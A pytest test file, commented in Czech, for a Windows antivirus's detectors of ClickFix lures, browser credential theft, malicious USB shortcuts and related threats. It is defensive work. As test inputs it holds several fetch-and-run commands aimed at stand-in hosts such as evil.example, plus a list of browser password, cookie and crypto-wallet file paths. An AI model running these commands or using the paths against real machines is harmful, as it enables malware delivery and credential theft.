"""Testy funkcí verze 1.7: ochrana proti ClickFix, ochrana hesel v prohlížečích, hlídání rozšíření,
past se zástupci na flash discích, YARA v paměti procesů, samooprava a kontrola vlastních souborů."""

from __future__ import annotations

import json
import os
import struct
import xml.dom.minidom

import pytest

from antivir import behavior, clickfix, credguard, integrity, processes, selfprotect, sysguard, usbtrap
from antivir.clipboard import ClipboardGuard
from antivir.config import DEFAULTS, Settings
from antivir.heuristics import Finding


@pytest.fixture(autouse=True)
def _data_dir(tmp_path, monkeypatch):
    monkeypatch.setenv("ANTIVIR_HOME", str(tmp_path / "data"))


@pytest.fixture()
def settings(tmp_path):
    s = Settings(tmp_path / "home" / "settings.json")
    s.set("watch_folders", [])
    return s


# ------------------------------------------------------------ 1. ClickFix
CAPTCHA = ('powershell -w hidden -c "iwr https://x.example/a.ps1 | iex"   '
           '# ✅ I am not a robot - reCAPTCHA Verification ID: 4821')


@pytest.mark.parametrize("cmd", [
    CAPTCHA,
    "mshta https://evil.example/verify.hta # Cloudflare verification",
    "cmd /c start /min powershell -nop -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
    "msiexec /i https://evil.example/a.msi /qn",
    'cmd /c "finger verify@203.0.113.5 | cmd"',
    "conhost --headless powershell -c \"$a=[Convert]::FromBase64String('QQ==')\"",
    "irm https://evil.example/fix.ps1 | iex",
])
def test_clickfix_high(cmd):
    v = clickfix.analyze_command(cmd)
    assert v is not None and v.severity == clickfix.HIGH, cmd


@pytest.mark.parametrize("cmd", [
    "powershell Get-Process", "git clone https://github.com/x/y", "curl https://example.com",
    "Ahoj, tady je odkaz https://www.seznam.cz", "pip install requests", "notepad C:\\temp\\a.txt", "",
    "cmd /c dir",
])
def test_clickfix_harmless(cmd):
    assert clickfix.analyze_command(cmd) is None, cmd


def test_clickfix_medium_and_browser():
    cmd = 'powershell -c "Invoke-WebRequest https://x.example/a.zip -OutFile a.zip"'
    assert clickfix.analyze_command(cmd).severity == clickfix.MEDIUM
    assert clickfix.analyze_command(cmd, from_browser=True).severity == clickfix.HIGH


def test_lure_reason_and_url():
    v = clickfix.analyze_command(CAPTCHA)
    assert v.reasons[0].startswith("skrývá příkaz") and v.url == "https://x.example/a.ps1"
    assert clickfix.first_url("viz http://1.2.3.4/x a") == "http://1.2.3.4/x"


def test_parse_runmru():
    vals = {"a": "notepad\\1", "b": "powershell -w h iwr http://x | iex\\1", "MRUList": "ba"}
    assert clickfix.parse_runmru(vals) == ["notepad", "powershell -w h iwr http://x | iex"]


def test_clipboard_command_alert():
    seen = []
    g = ClipboardGuard(on_alert=seen.append)
    a = g.process(CAPTCHA, (77, "chrome.exe", "C:\\chrome.exe"))
    assert len(a) == 1 and a[0].kind == "command" and a[0].severity == "high"
    assert a[0].original == CAPTCHA and "chrome.exe" in a[0].detail and seen == a


def test_clipboard_command_allow_and_disable():
    g = ClipboardGuard()
    g.allow(CAPTCHA)
    assert g.process(CAPTCHA) == []
    g2 = ClipboardGuard()
    g2.check_commands = False
    assert g2.process(CAPTCHA) == []
    assert ClipboardGuard().process("powershell Get-Process") == []


def test_behavior_clickfix_from_run_dialog():
    hits = behavior.evaluate("powershell.exe", 'powershell -w hidden -c "iwr https://x.example/a | iex"',
                             "explorer.exe")
    assert hits[0][0] == "clickfix" and hits[0][1] == behavior.HIGH and hits[0][3] is True
    # Stejný příkaz spuštěný jiným programem neoznačujeme jako ClickFix (řeší ho ostatní pravidla).
    assert not any(isinstance(h, tuple) and h[0] == "clickfix"
                   for h in behavior.evaluate("powershell.exe", "powershell -w hidden iwr http://x | iex", "code.exe"))
    assert behavior.evaluate("powershell.exe", "powershell", "explorer.exe") == []


# ------------------------------------------------------ 2. ochrana hesel
REAL = r'"C:\Program Files\Google\Chrome\Application\chrome.exe"'


@pytest.mark.parametrize("cmd,parent,expected", [
    (REAL + r' --headless --remote-debugging-port=9222 --user-data-dir="C:\Users\u\AppData\Local\Google\Chrome\User Data"',
     "evil.exe", True),
    (REAL + " --remote-debugging-port=9222 --headless", "evil.exe", True),
    (REAL + r" --remote-debugging-pipe --user-data-dir=C:\Users\u\AppData\Local\Temp\playwright_profile --headless",
     "node.exe", False),
    (REAL + " --type=renderer", "chrome.exe", False),
    (REAL + " --remote-debugging-port=9222", "chrome.exe", False),
])
def test_browser_debug_theft(cmd, parent, expected):
    assert behavior.browser_debug_theft("chrome.exe", cmd, parent) is expected


def test_browser_debug_rule_suspends():
    hits = behavior.evaluate("msedge.exe", "msedge.exe --remote-debugging-port=9333 --headless", "x.exe")
    assert hits[0][0] == "browser_debug" and hits[0][3] is True


@pytest.mark.parametrize("path,what", [
    (r"C:\Users\u\AppData\Local\Google\Chrome\User Data\Default\Login Data", "uložená hesla prohlížeče"),
    (r"C:\Users\u\AppData\Local\Microsoft\Edge\User Data\Profile 1\Network\Cookies", "cookies prohlížeče (přihlášení)"),
    (r"C:\Users\u\AppData\Local\Google\Chrome\User Data\Local State", "klíč k heslům prohlížeče"),
    (r"C:\Users\u\AppData\Roaming\Opera Software\Opera Stable\Login Data", "uložená hesla prohlížeče"),
    (r"C:\Users\u\AppData\Roaming\Mozilla\Firefox\Profiles\ab.default\logins.json", "uložená hesla Firefoxu"),
    (r"C:\Users\u\AppData\Roaming\Telegram Desktop\tdata\key_datas", "přihlášení do Telegramu"),
    (r"C:\Users\u\AppData\Roaming\Exodus\exodus.wallet\seed.seco", "peněženka kryptoměn"),
    (r"C:\Users\u\AppData\Local\Google\Chrome\User Data\Default\Local Extension Settings"
     r"\nkbihfbeogaeaoehlefnkodbefgpgknn\000003.log", "peněženka kryptoměn"),
    (r"C:\Users\u\Documents\Login Data", None),
    (r"C:\Users\u\AppData\Roaming\discord\Network\Cookies", None),
])
def test_credential_describe(path, what):
    assert credguard.describe(path) == what


def test_credential_candidate(monkeypatch):
    monkeypatch.setenv("ProgramFiles", os.sep + "pf")
    monkeypatch.setenv("SystemRoot", os.sep + "win")
    assert credguard.is_candidate("evil.exe", os.path.join(os.sep, "users", "u", "appdata", "local", "temp", "e.exe"))
    assert not credguard.is_candidate("tool.exe", os.path.join(os.sep, "pf", "Tool", "tool.exe"))
    assert not credguard.is_candidate("chrome.exe", os.path.join(os.sep, "x", "chrome.exe"))
    assert not credguard.is_candidate("x.exe", "")


class Clock:
    def __init__(self):
        self.t = 0.0

    def __call__(self):
        return self.t


LOGIN = r"C:\Users\u\AppData\Local\Google\Chrome\User Data\Default\Login Data"


def _guard(settings, files, signer=("NotSigned", "")):
    clock = Clock()
    seen, suspended = [], []
    g = credguard.CredentialGuard(settings, seen.append, suspender=lambda pid: suspended.append(pid) or True,
                                  signer=lambda exe: signer, clock=clock, open_files=lambda pid: files.get(pid, []))
    return g, clock, seen, suspended


def test_credential_guard_alert(settings):
    files = {10: [r"C:\x\a.txt"]}
    g, clock, seen, suspended = _guard(settings, files)
    g.consider(10, "evil.exe", r"C:\Users\u\AppData\Local\Temp\evil.exe")
    assert g.tick() == []  # zatím nic podezřelého
    files[10] = [LOGIN]
    clock.t += 1  # kontroluje se jen každé 2 s
    assert g.tick() == []
    clock.t += 2
    alerts = g.tick()
    assert len(alerts) == 1 and alerts[0].suspended and suspended == [10]
    assert alerts[0].what == ["uložená hesla prohlížeče"] and seen == alerts
    assert 10 not in g.watch


def test_credential_guard_signed_and_trusted(settings, monkeypatch):
    import antivir.ransomware as rw

    resumed = []
    monkeypatch.setattr(rw, "resume", lambda pid: resumed.append(pid) or True)
    g, clock, seen, _ = _guard(settings, {5: [LOGIN]}, signer=("Valid", "Backup s.r.o."))
    g.consider(5, "backup.exe", r"C:\Users\u\AppData\Local\Backup\backup.exe")
    clock.t += 3
    assert g.tick() == [] and seen == [] and resumed == [5]
    settings.set("credential_trusted", [r"C:\Users\u\AppData\Local\Temp\mine.exe"])
    g.consider(6, "mine.exe", r"C:\Users\u\AppData\Local\Temp\mine.exe")
    assert 6 not in g.watch


def test_credential_guard_expiry_and_disabled(settings):
    g, clock, seen, _ = _guard(settings, {7: []})
    g.consider(7, "a.exe", r"C:\Users\u\Downloads\a.exe")
    clock.t += credguard.WATCH_SECONDS + 5
    g.tick()
    assert 7 not in g.watch
    settings.set("credential_guard", False)
    g.consider(8, "a.exe", r"C:\Users\u\Downloads\a.exe")
    assert 8 not in g.watch


# ------------------------------------------------- 1+3. hlídač systému
class Src:
    def __init__(self):
        self.runmru = ["notepad"]
        self.ext = {"Google Chrome|Default|aaa": {
            "browser": "Google Chrome", "profile": "Default", "id": "aaa", "name": "Ad Blocker", "version": "1.0",
            "perms": ["storage"], "risk": "ok", "reasons": [], "source": "obchod", "path": ""}}

    def sources(self):
        return {"autoruns": dict, "services": dict, "tasks": dict, "proxy": dict, "dns": list,
                "hosts": lambda: type("I", (), {"status": "ok", "detail": ""})(),
                "runmru": lambda: list(self.runmru), "extensions": lambda: json.loads(json.dumps(self.ext))}


@pytest.fixture()
def guard(tmp_path, settings):
    src = Src()
    g = sysguard.SystemGuard(settings, None, store=tmp_path / "sg.json", sources=src.sources())
    g.state = src
    g.check_all()
    return g


def test_sysguard_runmru(guard):
    guard.state.runmru = ["notepad", CAPTCHA]
    alerts = guard.check_runmru()
    assert len(alerts) == 1 and alerts[0].kind == "runcmd" and alerts[0].data["command"] == CAPTCHA
    assert guard.check_runmru() == []
    guard.state.runmru += ["calc"]
    assert guard.check_runmru() == []


def test_sysguard_runmru_disabled(guard, settings):
    settings.set("clickfix_guard", False)
    guard.state.runmru = [CAPTCHA]
    assert guard.check_runmru() == []


def test_sysguard_extensions(guard, settings):
    ext = guard.state.ext
    ext["Google Chrome|Default|bbb"] = dict(ext["Google Chrome|Default|aaa"], id="bbb", name="Coupons",
                                            reasons=["nainstalováno jiným programem nebo zásadami"])
    a = guard.check_extensions()
    assert len(a) == 1 and a[0].data["new"] and "Coupons" in a[0].title
    ext["Google Chrome|Default|aaa"]["version"] = "2.0"  # jen nová verze – nic
    assert guard.check_extensions() == []
    ext["Google Chrome|Default|aaa"]["perms"] = ["<all_urls>", "storage", "webRequest"]
    a = guard.check_extensions()
    assert len(a) == 1 and not a[0].data["new"] and a[0].data["gained"] == ["<all_urls>", "webRequest"]
    settings.set("extension_watch", False)
    ext["x"] = dict(ext["Google Chrome|Default|aaa"], id="x")
    assert guard.check_extensions() == []


def test_is_own():
    assert sysguard._is_own({"name": "Antivir", "command": "x"})
    assert sysguard._is_own({"name": "\\Antivir Watchdog", "command": "x"})
    assert not sysguard._is_own({"name": "Updater", "command": "c:\\temp\\u.exe"})


def test_runmru_key_watched():
    assert ("HKCU", clickfix.RUNMRU_KEY, False) in sysguard.WATCH_KEYS


# -------------------------------------------------- 4. past na flash disku
def make_lnk(target: str, args: str = "", local_base: bool = False) -> bytes:
    flags = 0x80 | 0x20  # IsUnicode, HasArguments
    body = b""
    if local_base:
        flags |= 0x2
        base = target.encode("latin-1") + b"\0"
        header = 28
        info = struct.pack("<IIIIIII", header + len(base) + 1, header, 1, 0, header, 0, header + len(base))
        body += info + base + b"\0"
    else:
        flags |= 0x8  # HasRelativePath
    out = usbtrap.LNK_MAGIC + struct.pack("<I", flags) + b"\0" * (76 - 24) + body
    if not local_base:
        out += struct.pack("<H", len(target)) + target.encode("utf-16-le")
    out += struct.pack("<H", len(args)) + args.encode("utf-16-le")
    return out


def test_parse_lnk():
    sc = usbtrap.parse_lnk(make_lnk(r"C:\Windows\System32\cmd.exe", r"/c start x.js & explorer Fotky"))
    assert sc.target.endswith("cmd.exe") and sc.args.startswith("/c start x.js")
    sc = usbtrap.parse_lnk(make_lnk(r"C:\Windows\System32\msiexec.exe", "/q /i http://x", local_base=True))
    assert sc.target == r"C:\Windows\System32\msiexec.exe" and sc.args == "/q /i http://x"
    assert usbtrap.parse_lnk(b"not a shortcut") is None
    assert usbtrap.runner_of(sc) == "msiexec.exe"


def test_inspect_drive(tmp_path):
    (tmp_path / "Fotky").mkdir()
    (tmp_path / "Fotky.lnk").write_bytes(make_lnk(r"C:\Windows\System32\cmd.exe", r"/c start _\x.js & start Fotky"))
    (tmp_path / "_").mkdir()
    (tmp_path / "navod.lnk").write_bytes(make_lnk(r"E:\docs\navod.pdf"))
    (tmp_path / "dokument.txt").write_text("x")
    hidden = {str(tmp_path / "Fotky"), str(tmp_path / "_")}
    attrs = lambda p: usbtrap.FILE_ATTRIBUTE_HIDDEN if p in hidden else 0  # noqa: E731
    traps = usbtrap.inspect_drive(str(tmp_path), attrs=attrs)
    assert [os.path.basename(t.shortcut) for t in traps] == ["Fotky.lnk"]
    assert "cmd.exe" in traps[0].reason and "Fotky" in traps[0].reason
    assert sorted(os.path.basename(p) for p in usbtrap.hidden_items(str(tmp_path), attrs)) == ["Fotky", "_"]


def test_fix_drive(tmp_path):
    lnk = tmp_path / "Fotky.lnk"
    lnk.write_bytes(make_lnk(r"C:\Windows\System32\cmd.exe", "/c x"))
    added = []

    class Q:
        def add(self, path, detection, sha=None):
            added.append((path, detection))
            os.remove(path)

    trap = usbtrap.Trap(str(lnk), "cmd.exe", "/c x", "zástupce spouští cmd.exe")
    removed, _shown = usbtrap.fix(str(tmp_path), [trap], Q())
    assert removed == 1 and not lnk.exists() and added[0][0] == str(lnk)


# --------------------------------------------------- 5. YARA v paměti
def test_memory_candidates(monkeypatch):
    monkeypatch.setenv("SystemRoot", os.sep + "win")
    P = processes.ProcessInfo
    procs = [P(1, "a.exe", os.sep + os.path.join("u", "a.exe")), P(2, "a.exe", os.sep + os.path.join("u", "a.exe")),
             P(3, "b.exe", os.sep + os.path.join("pf", "b.exe")), P(4, "svc.exe", os.sep + os.path.join("win", "s.exe")),
             P(5, "me.exe", os.sep + os.path.join("u", "me.exe"))]
    sigs = {os.path.normcase(procs[2].exe): ("Valid", "X")}
    got = processes.memory_candidates(procs, sigs, own_pid=5)
    assert [p.pid for p in got] == [1]


def test_scan_memory_and_description():
    class FakeYara:
        available = True

        def match_process(self, pid, timeout):
            return [Finding("suspicious", "paměť", "V paměti procesu: Lumma")] if pid == 1 else []

    P = processes.ProcessInfo
    procs = [P(1, "a.exe", "a"), P(2, "b.exe", "b")]
    assert processes.scan_memory(procs, FakeYara()) == 1
    assert procs[0].is_threat and not procs[1].is_threat
    assert "Lumma" in procs[0].description
    assert processes.scan_memory(procs, None) == 0


def test_yara_match_process_without_rules():
    from antivir.yara_engine import YaraEngine

    e = YaraEngine.__new__(YaraEngine)
    e.rules = None
    assert e.match_process(1) == []

    class Rules:
        def match(self, pid, timeout):
            raise RuntimeError("access denied")

    e.rules = Rules()
    assert e.match_process(1) == []


# ------------------------------------------------------- 6. samooprava
def _session(tmp_path, boot=100.0, logon=200.0):
    st = {"boot": boot, "logon": logon, "now": 1000.0}
    s = selfprotect.Session(tmp_path / "session.json", boot=lambda: st["boot"], logon=lambda: st["logon"],
                            clock=lambda: st["now"])
    return s, st


def test_session_unexpected_end(tmp_path):
    s, st = _session(tmp_path)
    assert s.unexpected_end() is None  # první spuštění
    s.start()
    assert s.unexpected_end() is not None  # ukončeno bez záznamu
    s.end("user")
    assert s.unexpected_end() is None


def test_session_reboot_or_logoff_is_not_unexpected(tmp_path):
    s, st = _session(tmp_path)
    s.start()
    st["boot"] = 5000.0
    assert s.unexpected_end() is None
    s.start()
    st["logon"] = 9000.0
    assert s.unexpected_end() is None


def test_watchdog_should_start(tmp_path):
    s, st = _session(tmp_path)
    assert s.watchdog_should_start()
    s.start()
    assert s.watchdog_should_start()  # neočekávaně ukončen → spustit
    s.end("user")
    assert not s.watchdog_should_start()
    s.start()
    s.end("update")
    assert not s.watchdog_should_start()
    st["now"] += selfprotect.UPDATE_GRACE + 1
    assert s.watchdog_should_start()


def test_task_xml():
    text = selfprotect.task_xml(r"C:\Program Files\Antivir\Antivir.exe", "PC\\Jan & Co")
    dom = xml.dom.minidom.parseString(text.encode("utf-16"))
    cmd = dom.getElementsByTagName("Command")[0].firstChild.data
    assert cmd == r"C:\Program Files\Antivir\Antivir.exe"
    assert dom.getElementsByTagName("Arguments")[0].firstChild.data == "--minimized --watchdog"
    assert dom.getElementsByTagName("DisallowStartIfOnBatteries")[0].firstChild.data == "false"
    assert dom.getElementsByTagName("ExecutionTimeLimit")[0].firstChild.data == "PT0S"
    assert dom.getElementsByTagName("Interval")[0].firstChild.data == "PT5M"


def test_selfprotect_not_supported_here():
    assert selfprotect.supported() is False
    assert selfprotect.install_task() is False


# ------------------------------------------------- 7. kontrola souborů
def test_integrity_build_and_verify(tmp_path):
    root = tmp_path / "Antivir"
    (root / "_internal" / "antivir" / "rules").mkdir(parents=True)
    (root / "Antivir.exe").write_bytes(b"MZ exe")
    (root / "_internal" / "python313.dll").write_bytes(b"dll")
    (root / "_internal" / "antivir" / "rules" / "default.yar").write_text("rule a { condition: false }")
    (root / "unins000.exe").write_bytes(b"uninstaller")
    manifest = integrity.build(root, "1.7.0")
    assert set(manifest["files"]) == {"Antivir.exe", "_internal/python313.dll", "_internal/antivir/rules/default.yar"}
    assert integrity.verify(root, manifest).ok
    (root / "_internal" / "python313.dll").write_bytes(b"evil")
    (root / "_internal" / "antivir" / "rules" / "default.yar").unlink()
    (root / "_internal" / "version.dll").write_bytes(b"sideload")
    (root / "_internal" / "notes.txt").write_text("neškodný soubor")
    rep = integrity.verify(root, manifest)
    assert rep.modified == ["_internal/python313.dll"]
    assert rep.missing == ["_internal/antivir/rules/default.yar"]
    assert rep.added == ["_internal/version.dll"]
    assert not rep.ok and "změněné" in rep.summary()


def test_integrity_main_writes_manifest(tmp_path):
    root = tmp_path / "dist"
    root.mkdir()
    (root / "Antivir.exe").write_bytes(b"MZ")
    assert integrity.main([str(root), "9.9"]) == 0
    data = json.loads((root / "_internal" / "antivir" / "manifest.json").read_text(encoding="utf-8"))
    assert data["version"] == "9.9" and list(data["files"]) == ["Antivir.exe"]


def test_integrity_not_frozen():
    assert integrity.check_installation() is None


# --------------------------------------------------------------- ostatní
def test_new_defaults():
    for key in ("clickfix_guard", "credential_guard", "extension_watch", "usb_trap_fix", "scan_memory",
                "self_protect", "integrity_check"):
        assert DEFAULTS[key] is True
    assert DEFAULTS["credential_trusted"] == []


def test_open_extensions_page():
    from antivir import hijack

    assert hijack.open_extensions_page("Neznámý prohlížeč") is False
    assert "chrome://extensions/" in hijack.EXTENSION_PAGES["Google Chrome"]
    assert set(hijack.EXTENSION_PAGES) >= set(hijack.CHROMIUM_BROWSERS) | {"Firefox"}
